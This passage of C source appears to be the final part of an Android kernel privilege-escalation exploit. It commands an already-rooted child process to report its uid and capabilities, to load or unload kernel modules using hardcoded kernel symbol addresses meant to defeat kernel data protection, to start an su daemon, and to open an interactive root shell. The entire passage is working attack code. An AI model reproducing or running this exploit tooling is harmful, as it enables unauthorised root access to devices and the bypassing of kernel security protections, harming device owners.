        read_full_timeout(ev.st_r, ids, sizeof(ids), 3000) == 0) {
        printf("[+] child uid=%u euid=%u gid=%u egid=%u\n",
               ids[0], ids[1], ids[2], ids[3]);
    }
    if (write(ev.go_w, "V", 1) == 1) {
        struct pollfd pfd = { .fd = ev.st_r, .events = POLLIN };
        if (poll(&pfd, 1, 2000) > 0) {
            char line[256];
            ssize_t r = read(ev.st_r, line, sizeof(line) - 1);
            if (r > 0) {
                line[r] = 0;
                printf("[+] child caps: %s", line);
            }
        }
    }
    if (write(ev.go_w, "I", 1) == 1) {
        uint64_t idc[3] = { 0, 0, 0 };
        if (read_full_timeout(ev.st_r, idc, sizeof(idc), 2000) == 0)
            printf("[+] child uid=%llu euid=%llu CapEff=%#llx\n",
                   (unsigned long long)idc[0], (unsigned long long)idc[1],
                   (unsigned long long)idc[2]);
    }
    if (load_mod) {
        struct mod_op_result res;
        char kdp_params[512];
        uint32_t len = (uint32_t)strlen(load_mod);
        uint32_t plen;
        const char *params = mod_params ? mod_params : "";

        if (kdp_root) {
            unsigned long long slide = g_slide;
            snprintf(kdp_params, sizeof(kdp_params),
                     "prepare_ro_creds_addr=0x%llx kdp_assign_pgd_addr=0x%llx "
                     "put_cred_addr=0x%llx get_task_creds_addr=0x%llx "
                     "set_task_creds_addr=0x%llx real_cred_off=0x800 cred_off=0x808",
                     (unsigned long long)(0xffffffc010f53630ULL + slide),
                     (unsigned long long)(0xffffffc010f53c28ULL + slide),
                     (unsigned long long)(0xffffffc010f53380ULL + slide),
                     (unsigned long long)(0xffffffc0107bc3f4ULL + slide),
                     (unsigned long long)(0xffffffc0107bc588ULL + slide));
            params = kdp_params;
            printf("[+] kdp params: %s\n", params);
        }
        plen = (uint32_t)strlen(params);
        memset(&res, 0, sizeof(res));
        if (write(ev.go_w, "M", 1) == 1 &&
            write(ev.go_w, &len, sizeof(len)) == (ssize_t)sizeof(len) &&
            write(ev.go_w, load_mod, len) == (ssize_t)len &&
            write(ev.go_w, &plen, sizeof(plen)) == (ssize_t)sizeof(plen) &&
            (plen == 0 || write(ev.go_w, params, plen) == (ssize_t)plen) &&
            read_full_timeout(ev.st_r, &res, sizeof(res), 30000) == 0) {
            printf("[+] child finit_module(%s): ret=%d errno=%d (%s) in_proc_modules=%d\n",
                   load_mod, res.ret, res.err, strerror(res.err), res.found);
            printf("[*] diag: modules_disabled=%s seccomp=%d delete_nonexistent: ret=%d errno=%d (%s) chroot(/): ret=%d errno=%d (%s)\n",
                   res.mods_disabled, res.seccomp, res.del_ret, res.del_err,
                   strerror(res.del_err), res.chroot_ret, res.chroot_err,
                   strerror(res.chroot_err));
            printf("[*] diag: cmdline=%s\n", res.cmdline);
            if (res.line[0])
                printf("[+] /proc/modules: %s", res.line);
        } else {
            printf("[-] child module load: no response\n");
        }
        if (write(ev.go_w, "I", 1) == 1) {
            uint64_t idc[3] = { 0, 0, 0 };
            if (read_full_timeout(ev.st_r, idc, sizeof(idc), 3000) == 0)
                printf("[+] after mod: child uid=%llu euid=%llu CapEff=%#llx\n",
                       (unsigned long long)idc[0], (unsigned long long)idc[1],
                       (unsigned long long)idc[2]);
        }
        if (write(ev.go_w, "V", 1) == 1) {
            struct pollfd pfd = { .fd = ev.st_r, .events = POLLIN };
            if (poll(&pfd, 1, 2000) > 0) {
                char line[256];
                ssize_t r = read(ev.st_r, line, sizeof(line) - 1);
                if (r > 0) {
                    line[r] = 0;
                    printf("[+] after mod: child caps: %s", line);
                }
            }
        }
    }
    if (unload_mod) {
        struct mod_op_result res;
        uint32_t len = (uint32_t)strlen(unload_mod);
        uint32_t plen = 0;
        memset(&res, 0, sizeof(res));
        if (write(ev.go_w, "U", 1) == 1 &&
            write(ev.go_w, &len, sizeof(len)) == (ssize_t)sizeof(len) &&
            write(ev.go_w, unload_mod, len) == (ssize_t)len &&
            write(ev.go_w, &plen, sizeof(plen)) == (ssize_t)sizeof(plen) &&
            read_full_timeout(ev.st_r, &res, sizeof(res), 15000) == 0) {
            printf("[+] child delete_module(%s): ret=%d errno=%d (%s) still_loaded=%d\n",
                   unload_mod, res.ret, res.err, strerror(res.err), res.found);
        } else {
            printf("[-] child module unload: no response\n");
        }
    }
    if (su_daemon_flag) {
        uint32_t sret = ~0u;
        if (write(ev.go_w, "D", 1) == 1 &&
            read_full_timeout(ev.st_r, &sret, sizeof(sret), 5000) == 0) {
            printf("[+] su daemon: %s (ret=%u)\n",
                   sret == 0 ? "started" : "failed", sret);
        } else {
            printf("[-] su daemon start: no response\n");
        }
    }
    if (pty_test) {
        int status = 0;
        if (write(ev.go_w, "P", 1) == 1) {
            printf("[+] running pty test in root child\n");
        } else {
            printf("[-] failed to send pty test\n");
        }
        waitpid(ev.pid, &status, 0);
        printf("[+] pty test child exit status=%d\n",
               WIFEXITED(status) ? WEXITSTATUS(status) : -1);
        return 0;
    }
    if (shell_mode) {
        const char *scmd = shell_cmd ? shell_cmd : "";
        uint32_t slen = (uint32_t)strlen(scmd);
        int status = 0;

        if (write(ev.go_w, "S", 1) == 1 &&
            write(ev.go_w, &slen, sizeof(slen)) == (ssize_t)sizeof(slen) &&
            (slen == 0 || write(ev.go_w, scmd, slen) == (ssize_t)slen)) {
            printf("[+] executing root shell (%s)\n",
                   slen ? scmd : "/system/bin/sh -i");
        } else {
            printf("[-] failed to send shell request\n");
            (void)!write(ev.go_w, "Q", 1);
        }
        waitpid(ev.pid, &status, 0);
        printf("[+] shell exit status=%d\n",
               WIFEXITED(status) ? WEXITSTATUS(status) : -1);
        return 0;
    }
    (void)!write(ev.go_w, "Q", 1);
    int status = 0;
    waitpid(ev.pid, &status, 0);
    printf("[+] child exit status=%d\n", WIFEXITED(status) ? WEXITSTATUS(status) : -1);
    return 0;
}
